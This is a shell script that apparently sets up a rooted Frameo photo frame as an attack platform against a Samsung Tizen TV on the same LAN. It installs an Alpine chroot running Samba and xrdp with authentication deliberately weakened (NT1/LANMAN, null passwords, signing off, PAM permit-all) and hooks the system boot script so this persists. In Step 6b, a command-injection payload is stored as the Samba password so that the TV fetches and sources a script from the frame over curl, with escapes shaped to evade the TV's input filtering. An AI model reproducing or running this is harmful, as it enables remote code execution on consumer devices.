#!/system/bin/sh
# Glass Home — Frameo fresh setup (run via: adb shell su -c "sh /sdcard/setup_frameo.sh")
# Sets up Alpine Linux chroot with Samba (NT1-SMB3 + persistent samba-dcerpcd) and
# xrdp (Xorg/xorgxrdp, rdpdr enabled for chansrv, PAM pam_permit.so) on the Frameo photo frame.
# Frameo: 192.168.0.139, Android 6 (rooted), ADB on port 5555
# TV:     192.168.0.122, Samsung UA75TU8000, Tizen 5.5
set -e

ALPINE_DIR=/data/local/tmp/alpine
ALPINE_URL="https://dl-cdn.alpinelinux.org/alpine/v3.21/releases/armv7/alpine-minirootfs-3.21.3-armv7.tar.gz"
ALPINE_TAR=/data/local/tmp/alpine-mini.tar.gz
FILES_DIR=/sdcard/Android/data/au.glasshome.framesync/files

echo "=== Glass Home Frameo Setup ==="
echo "Step 1: Stop any running chroot daemons and unmount"
if [ -x "$ALPINE_DIR/bin/busybox" ]; then
    chroot "$ALPINE_DIR" /bin/sh -c "export PATH=/usr/sbin:/usr/bin:/sbin:/bin; killall xrdp xrdp-sesman Xorg smbd nmbd samba-dcerpcd rpcd_classic rpcd_winreg 2>/dev/null || true"
    sleep 1
fi
for m in "$ALPINE_DIR/dev/shm" "$ALPINE_DIR/dev/pts" "$ALPINE_DIR/dev" "$ALPINE_DIR/proc" "$ALPINE_DIR/sys" "$ALPINE_DIR/tmp"; do
    umount "$m" 2>/dev/null || true
    umount -l "$m" 2>/dev/null || true
done

# CRITICAL: never rm -rf the chroot while a bind mount under it is still live —
# that would recurse into the host's /dev, /proc, /sys and destroy device nodes
# (brick risk). If anything under $ALPINE_DIR is still mounted, stop here.
if grep -q " ${ALPINE_DIR}/" /proc/mounts 2>/dev/null; then
    echo "ERROR: mounts still present under $ALPINE_DIR after unmount:" >&2
    grep " ${ALPINE_DIR}/" /proc/mounts >&2
    echo "Refusing to delete the chroot while host binds are mounted. Reboot the frame and re-run." >&2
    exit 1
fi

echo "Step 2: Download Alpine Linux minirootfs (if not cached)"
if [ ! -f "$ALPINE_TAR" ]; then
    if command -v wget >/dev/null 2>&1; then
        wget -O "$ALPINE_TAR" "$ALPINE_URL"
    elif command -v curl >/dev/null 2>&1; then
        curl -L -o "$ALPINE_TAR" "$ALPINE_URL"
    else
        echo "ERROR: Neither wget nor curl available. Push alpine-mini.tar.gz manually to $ALPINE_TAR."
        exit 1
    fi
fi

echo "Step 3: Extract Alpine chroot"
rm -rf "$ALPINE_DIR"
mkdir -p "$ALPINE_DIR"
cd "$ALPINE_DIR"
tar xzf "$ALPINE_TAR"

echo "Step 4: Configure DNS and APK repos"
printf "nameserver 8.8.8.8\nnameserver 1.1.1.1\n" > "$ALPINE_DIR/etc/resolv.conf"
cat > "$ALPINE_DIR/etc/apk/repositories" << 'EOF'
https://dl-cdn.alpinelinux.org/alpine/v3.21/main
https://dl-cdn.alpinelinux.org/alpine/v3.21/community
EOF

echo "Step 5: Mount filesystems for chroot"
grep -q "$ALPINE_DIR/proc" /proc/mounts || mount -o bind /proc "$ALPINE_DIR/proc"
grep -q "$ALPINE_DIR/sys" /proc/mounts || mount -o bind /sys "$ALPINE_DIR/sys"
grep -q "$ALPINE_DIR/dev " /proc/mounts || mount -o bind /dev "$ALPINE_DIR/dev"
mkdir -p "$ALPINE_DIR/dev/pts" "$ALPINE_DIR/dev/shm" "$ALPINE_DIR/tmp"
grep -q "$ALPINE_DIR/dev/pts" /proc/mounts || mount -o bind /dev/pts "$ALPINE_DIR/dev/pts"
grep -q "$ALPINE_DIR/tmp" /proc/mounts || mount -t tmpfs tmpfs "$ALPINE_DIR/tmp"
grep -q "$ALPINE_DIR/dev/shm" /proc/mounts || mount -t tmpfs -o size=64m tmpfs "$ALPINE_DIR/dev/shm"

echo "Step 6: Install packages and create 'tv' UNIX + Samba account"
chroot "$ALPINE_DIR" /bin/sh << 'CHROOTEOF'
export PATH=/usr/sbin:/usr/bin:/sbin:/bin
apk update
apk add samba xrdp xorgxrdp xorg-server xf86-video-dummy xterm openssl
id tv >/dev/null 2>&1 || adduser -D -s /bin/sh tv
mkdir -p /srv/tiz0wn /var/log/samba /var/run/samba /var/cache/samba /var/lock /var/lib/samba/private /var/run/xrdp /tmp/.xrdp
echo "Glass Home TV" > /srv/tiz0wn/readme.txt
chown -R tv:tv /srv/tiz0wn
xrdp-keygen xrdp /etc/xrdp/rsakeys.ini 2>/dev/null || true
CHROOTEOF

echo "Step 6b: Add 'tv' to Samba passdb (password matches TV's stored CIFS credential)"
# Payload uses ${IFS} not spaces (TV IME strips spaces), /usr/bin/curl not bare curl
# (env -i clears PATH), write-then-source not pipe (TV IME drops | on paste).
# This MUST match what the TV has in its Remote PC password field exactly.
SMB_PW='$(/usr/bin/curl${IFS}http://192.168.0.139:18080/d${IFS}>/tmp/x$$)$(.${IFS}/tmp/x$$)'
printf '%s\n%s\n' "$SMB_PW" "$SMB_PW" | chroot "$ALPINE_DIR" /usr/bin/smbpasswd -L -s -a tv
chroot "$ALPINE_DIR" /usr/bin/smbpasswd -L -e tv

echo "Step 7: Configure Samba (NT1-SMB3 + persistent samba-dcerpcd/rpcd_classic)"
cat > "$ALPINE_DIR/etc/samba/smb.conf" << 'SMBEOF'
[global]
workgroup = WORKGROUP
server string = TIZ0WN
security = user
map to guest = Bad Password
guest account = tv
server min protocol = NT1
server max protocol = SMB3
ntlm auth = ntlmv1-permitted
server signing = disabled
passdb backend = tdbsam
raw NTLMv2 auth = yes
lanman auth = yes
null passwords = yes
restrict anonymous = 0
client min protocol = NT1
load printers = no
printing = bsd
printcap name = /dev/null
disable spoolss = yes
rpc start on demand helpers = no
rpcd_classic:num_workers = 1
rpcd_classic:idle_seconds = 1000000000
rpcd_winreg:num_workers = 1
rpcd_winreg:idle_seconds = 1000000000
log level = 3 smb2:5
log file = /var/log/samba/log.%m
max log size = 5000

[TIZ0WN]
path = /srv/tiz0wn
browseable = yes
read only = yes
guest ok = yes
force user = tv
force group = tv
SMBEOF

echo "Step 8: Configure xrdp (enable rdpdr for chansrv; allow any password via PAM)"
# rdpdr MUST be true: upstream monitors xrdp-chansrv as running. The TV's Remote PC
# may need the rdpdr channel negotiated to trigger the CIFS mount path via Shared Folder.
# chansrv only starts when rdpdr=true in xrdp.ini (use Alpine chroot sed; toybox sed trips on non-ASCII bytes).
chroot "$ALPINE_DIR" /bin/sed -i 's/^rdpdr=.*/rdpdr=true/' /etc/xrdp/xrdp.ini

# PAM permit-all for xrdp-sesman so TV Remote PC login succeeds with any password
mkdir -p "$ALPINE_DIR/etc/pam.d"
cat > "$ALPINE_DIR/etc/pam.d/xrdp-sesman" << 'PAMEOF'
#%PAM-1.0
auth       required     pam_permit.so
account    required     pam_permit.so
password   required     pam_permit.so
session    required     pam_permit.so
PAMEOF

echo "Step 9: Create /data/local/tmp/alpine-boot.sh"
cat > /data/local/tmp/alpine-boot.sh << 'BOOTEOF'
#!/system/bin/sh
# Started on boot by /system/bin/install-recovery.sh (from /init.rc flash_recovery service)
# and safe to re-run by hand. Brings up Alpine chroot Samba (445) + persistent RPC + xrdp (3389).
ROOT=/data/local/tmp/alpine
LOG=/data/local/tmp/alpine-boot.log
LOCK=/data/local/tmp/.alpine-boot.lock
export PATH=/system/bin:/system/xbin:/sbin
log() { echo "$(date 2>/dev/null) $*" >> "$LOG"; }

if ! mkdir "$LOCK" 2>/dev/null; then
  OLD_PID=$(cat "$LOCK/.pid" 2>/dev/null || true)
  if [ -n "$OLD_PID" ] && kill -0 "$OLD_PID" 2>/dev/null; then
    log "alpine-boot already running (pid=$OLD_PID); skipping"
    exit 0
  fi
  rm -rf "$LOCK" 2>/dev/null || true
  if ! mkdir "$LOCK" 2>/dev/null; then
    log "alpine-boot lock contention; skipping"
    exit 0
  fi
fi
echo $$ > "$LOCK/.pid" 2>/dev/null || true
trap 'rm -rf "$LOCK" 2>/dev/null' EXIT INT TERM

if [ -f "$LOG" ] && [ "$(wc -c < "$LOG" 2>/dev/null || echo 0)" -gt 65536 ]; then
  : > "$LOG"
fi
log "alpine-boot starting (pid=$$)"

i=0
while [ "$(getprop sys.boot_completed 2>/dev/null)" != "1" ] && [ $i -lt 150 ]; do
  sleep 2; i=$((i+1))
done
if [ ! -x "$ROOT/bin/busybox" ]; then
  log "chroot missing at $ROOT; aborting"
  exit 0
fi
# Wait up to 60s for NTP clock sync (RTC boots at 2021; a +5yr wall-clock jump breaks Samba tevent timers)
t=0
while [ "$(date +%Y 2>/dev/null || echo 1970)" -lt 2025 ] && [ $t -lt 30 ]; do
  sleep 2; t=$((t+1))
done
log "clock ready: $(date 2>/dev/null) (waited $((t*2))s)"
sleep 2

start_services() {
  grep -q "$ROOT/proc" /proc/mounts || mount -o bind /proc "$ROOT/proc"
  grep -q "$ROOT/sys" /proc/mounts || mount -o bind /sys "$ROOT/sys"
  grep -q "$ROOT/dev " /proc/mounts || mount -o bind /dev "$ROOT/dev"
  grep -q "$ROOT/dev/pts" /proc/mounts || mount -o bind /dev/pts "$ROOT/dev/pts"
  grep -q "$ROOT/tmp" /proc/mounts || mount -t tmpfs tmpfs "$ROOT/tmp"
  grep -q "$ROOT/dev/shm" /proc/mounts || (mkdir -p "$ROOT/dev/shm"; mount -t tmpfs -o size=64m tmpfs "$ROOT/dev/shm")

  # Standalone samba-dcerpcd with only rpcd_classic + rpcd_winreg
  chroot "$ROOT" /bin/sh -c "export PATH=/usr/sbin:/usr/bin:/sbin:/bin; mkdir -p /var/run/samba /var/log/samba /var/cache/samba /var/lock /var/lib/samba/private; pidof samba-dcerpcd >/dev/null || { setsid /usr/lib/samba/samba-dcerpcd --daemon --no-process-group /usr/lib/samba/rpcd_classic /usr/lib/samba/rpcd_winreg </dev/null >/dev/null 2>&1 & }"
  sleep 2
  chroot "$ROOT" /bin/sh -c "export PATH=/usr/sbin:/usr/bin:/sbin:/bin; (pidof smbd >/dev/null || netstat -ltn 2>/dev/null | grep -q ':445 ') || { rm -f /var/run/samba/smbd.pid; smbd -D </dev/null >/dev/null 2>&1; }"
  chroot "$ROOT" /bin/sh -c "export PATH=/usr/sbin:/usr/bin:/sbin:/bin; pidof nmbd >/dev/null || { rm -f /var/run/samba/nmbd.pid; nmbd -D </dev/null >/dev/null 2>&1; }"
  sleep 2
  # Pre-warm rpcd_classic + rpcd_winreg so the first TV share enumeration returns in <100ms
  chroot "$ROOT" /bin/sh -c "export PATH=/usr/sbin:/usr/bin:/sbin:/bin; smbclient -L 127.0.0.1 -N -m SMB3 >/dev/null 2>&1 || true"

  # xrdp-sesman + xrdp under setsid so they survive boot script teardown
  chroot "$ROOT" /bin/sh -c "export PATH=/usr/sbin:/usr/bin:/sbin:/bin; mkdir -p /var/run/xrdp /tmp/.xrdp; if ! pidof xrdp-sesman >/dev/null; then rm -f /var/run/xrdp/sesman.socket /var/run/xrdp/xrdp-sesman.pid; setsid xrdp-sesman --nodaemon </dev/null >/var/log/xrdp-sesman-out.log 2>&1 & fi; sleep 1; pidof xrdp >/dev/null || { setsid xrdp --nodaemon </dev/null >/var/log/xrdp-out.log 2>&1 & }"

  # Shield Alpine daemons from Android's Low Memory Killer (keep -1000 if inherited from init)
  for p in $(chroot "$ROOT" /bin/pidof samba-dcerpcd rpcd_classic rpcd_winreg smbd nmbd xrdp-sesman xrdp 2>/dev/null); do
    if [ -w "/proc/$p/oom_score_adj" ] && [ "$(cat "/proc/$p/oom_score_adj" 2>/dev/null || echo 0)" -gt -800 ]; then
      echo -800 > "/proc/$p/oom_score_adj" 2>/dev/null || true
    fi
  done
}

n=0
while [ $n -lt 3 ]; do
  start_services
  sleep 2
  if chroot "$ROOT" /bin/sh -c "export PATH=/usr/sbin:/usr/bin:/sbin:/bin; pidof samba-dcerpcd >/dev/null && pidof smbd >/dev/null && pidof xrdp-sesman >/dev/null && pidof xrdp >/dev/null"; then
    log "all services up (attempt $((n+1)))"
    break
  fi
  log "retrying service start (attempt $((n+1)))"
  n=$((n+1)); sleep 4
done
# Ensure GlassHomeSync (:18080) starts right away without waiting 4-5 min for Android BOOT_COMPLETED queue
am startservice -n au.glasshome.framesync/.SyncService >/dev/null 2>&1 || true

# Spawn a lightweight 60s self-healing watchdog (unless --once was passed or watchdog is already running)
WD_LOCK=/data/local/tmp/.alpine-watchdog.lock
WD_ACTIVE=0
if [ -d "$WD_LOCK" ]; then
  WD_PID=$(cat "$WD_LOCK/.pid" 2>/dev/null || true)
  if [ -n "$WD_PID" ] && kill -0 "$WD_PID" 2>/dev/null; then
    WD_ACTIVE=1
  else
    rm -rf "$WD_LOCK" 2>/dev/null || true
  fi
fi
if [ "${1:-}" != "--once" ] && [ "$WD_ACTIVE" -eq 0 ] && mkdir "$WD_LOCK" 2>/dev/null; then
  (
    # NOTE: $$ inside this subshell is the PARENT boot script's PID, not this
    # watchdog's, so the parent records the real PID ($!) below. Here we only
    # arrange to clean the lock up when this watchdog itself exits.
    trap 'rm -rf "$WD_LOCK" 2>/dev/null' EXIT INT TERM
    while true; do
      sleep 60
      if ! chroot "$ROOT" /bin/sh -c "export PATH=/usr/sbin:/usr/bin:/sbin:/bin; pidof samba-dcerpcd >/dev/null && pidof smbd >/dev/null && pidof xrdp-sesman >/dev/null && pidof xrdp >/dev/null"; then
        log "watchdog: healing Alpine chroot services"
        start_services
      fi
      if ! netstat -ltn 2>/dev/null | grep -q ":18080 "; then
        log "watchdog: restarting SyncService (:18080)"
        am startservice -n au.glasshome.framesync/.SyncService >/dev/null 2>&1 || true
      fi
    done
  ) </dev/null >>"$LOG" 2>&1 &
  WD_REAL_PID=$!
  echo "$WD_REAL_PID" > "$WD_LOCK/.pid" 2>/dev/null || true
  log "watchdog started (pid=$WD_REAL_PID)"
fi
log "alpine-boot done"
BOOTEOF
chmod 755 /data/local/tmp/alpine-boot.sh

echo "Step 10: Hook /system/bin/install-recovery.sh (executed by /init.rc on boot)"
# Always put /system back read-only, even if a step below fails under `set -e`:
# leaving /system writable across a reboot is a security/integrity hazard.
mount -o remount,rw /system
trap 'sync 2>/dev/null; mount -o remount,ro /system 2>/dev/null || true' EXIT INT TERM
[ -f /system/bin/install-recovery.sh.bak ] || cp -p /system/bin/install-recovery.sh /system/bin/install-recovery.sh.bak
if ! grep -q "alpine-boot.sh" /system/bin/install-recovery.sh; then
    printf '\n# Glass Home Alpine chroot (Samba + persistent RPC + xrdp)\nif [ -x /data/local/tmp/alpine-boot.sh ]; then\n  setsid /system/bin/sh /data/local/tmp/alpine-boot.sh </dev/null >/data/local/tmp/alpine-boot.log 2>&1 &\nfi\n' >> /system/bin/install-recovery.sh
fi
chmod 750 /system/bin/install-recovery.sh
chown root:root /system/bin/install-recovery.sh
sync
mount -o remount,ro /system
trap - EXIT INT TERM

echo "Step 11: Start services now"
sh /data/local/tmp/alpine-boot.sh

echo "Step 12: Place diag.sh for the relay server"
mkdir -p "$FILES_DIR"
if [ -f /sdcard/diag.sh ]; then
    cp /sdcard/diag.sh "$FILES_DIR/diag.sh"
    echo "diag.sh copied from /sdcard/diag.sh"
elif [ -f /data/local/tmp/diag.sh ]; then
    cp /data/local/tmp/diag.sh "$FILES_DIR/diag.sh"
    echo "diag.sh copied from /data/local/tmp/diag.sh"
else
    echo "NOTE: Push diag.sh to $FILES_DIR/diag.sh if not already present."
fi

echo ""
echo "=== Verification ==="
sleep 2
SAMBA_OK="NO"; DCERPC_OK="NO"; XRDP_OK="NO"; GHS_OK="NO"; DIAG_OK="NO"
netstat -ltn 2>/dev/null | grep -q ":445 " && SAMBA_OK="YES"
chroot "$ALPINE_DIR" /bin/sh -c "pidof samba-dcerpcd >/dev/null && pidof rpcd_classic >/dev/null" && DCERPC_OK="YES"
netstat -ltn 2>/dev/null | grep -q ":3389 " && XRDP_OK="YES"
netstat -ltn 2>/dev/null | grep -q ":18080 " && GHS_OK="YES"
[ -f "$FILES_DIR/diag.sh" ] && DIAG_OK="YES"
echo "Samba (445):              $SAMBA_OK"
echo "Persistent RPC (dcerpcd): $DCERPC_OK"
echo "xrdp (3389):              $XRDP_OK"
echo "GlassHomeSync (18080):    $GHS_OK"
echo "diag.sh in place:         $DIAG_OK"
